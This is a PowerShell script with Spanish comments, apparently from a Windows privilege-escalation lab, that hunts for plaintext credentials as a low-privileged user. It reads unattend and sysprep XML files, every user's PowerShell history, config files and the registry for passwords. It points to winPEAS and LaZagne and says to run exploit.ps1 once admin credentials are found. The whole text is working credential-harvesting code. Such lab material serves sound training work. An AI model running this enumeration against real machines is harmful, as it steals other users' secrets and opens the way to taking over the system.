# === ENUMERAR: caza de credenciales (Password Hunting) ===
# Ejecutar como el usuario SIN privilegios (p. ej. 'lowpriv').
# Recorre las ubicaciones clasicas donde suelen quedar credenciales en claro.
$ErrorActionPreference = 'SilentlyContinue'
Write-Host "[*] Cazando credenciales en el sistema...`n" -ForegroundColor Cyan

# 1. Ficheros de instalacion desatendida (unattend / sysprep)
Write-Host "[1] Unattend / Sysprep XML:" -ForegroundColor Cyan
$xmls = @(
  'C:\Windows\Panther\Unattend.xml','C:\Windows\Panther\Autounattend.xml',
  'C:\Windows\System32\Sysprep\unattend.xml','C:\Windows\System32\Sysprep\Panther\unattend.xml'
)
foreach ($x in $xmls) { if (Test-Path $x) {
  Write-Host "    [+] $x" -ForegroundColor Red
  (Select-String -Path $x -Pattern '<Value>|<Username>|Password').Line.Trim() | ForEach-Object { Write-Host "        $_" }
}}

# 2. Historial de consola de PowerShell (PSReadLine) de todos los perfiles + Public
Write-Host "`n[2] Historial de PowerShell:" -ForegroundColor Cyan
$hist = @(Get-ChildItem 'C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt' -ErrorAction SilentlyContinue) +
        @(Get-ChildItem 'C:\Users\Public' -Recurse -Filter 'ConsoleHost_history.txt' -ErrorAction SilentlyContinue)
foreach ($h in $hist) {
  $m = Select-String -Path $h.FullName -Pattern 'pass|cred|/user:|secure' -ErrorAction SilentlyContinue
  if ($m) { Write-Host "    [+] $($h.FullName)" -ForegroundColor Red; $m.Line.Trim() | ForEach-Object { Write-Host "        $_" } }
}

# 3. Ficheros de configuracion / texto con 'password' en el CONTENIDO
Write-Host "`n[3] 'password' en el contenido (config/txt/ini):" -ForegroundColor Cyan
$dirs = 'C:\Apps','C:\inetpub','C:\Users\Public','C:\Scripts','C:\Temp'
foreach ($d in $dirs) { if (Test-Path $d) {
  Get-ChildItem $d -Recurse -Include *.config,*.xml,*.ini,*.txt,*.ps1,*.bat -ErrorAction SilentlyContinue |
    Select-String -Pattern 'password\s*=|pwd\s*=|Password>' -ErrorAction SilentlyContinue |
    ForEach-Object { Write-Host "    [+] $($_.Path): $($_.Line.Trim())" -ForegroundColor Red }
}}

# 4. Ficheros con 'pass' / 'cred' en el NOMBRE
Write-Host "`n[4] Ficheros con 'pass'/'cred' en el nombre:" -ForegroundColor Cyan
Get-ChildItem 'C:\Users','C:\Apps','C:\Temp' -Recurse -Include *pass*,*cred* -ErrorAction SilentlyContinue |
  ForEach-Object { Write-Host "    [+] $($_.FullName)" -ForegroundColor Red }

# 5. Registro de Windows
Write-Host "`n[5] Registro (valores 'password'):" -ForegroundColor Cyan
reg query HKLM\SOFTWARE\LabApp 2>$null
(reg query HKLM /f password /t REG_SZ /s 2>$null | Select-String 'Password' | Select-Object -First 10) | ForEach-Object { Write-Host "    $_" }

Write-Host "`n[i] Automatico:  winPEAS (seccion 'Searching passwords'), LaZagne, PrivescCheck." -ForegroundColor Yellow
Write-Host "[i] Manual rapido:  findstr /sim password *.xml *.ini *.txt   +   reg query HKLM /f password /t REG_SZ /s" -ForegroundColor Yellow
Write-Host "[i] Si encuentras credenciales de un admin, ejecuta exploit.ps1." -ForegroundColor Yellow
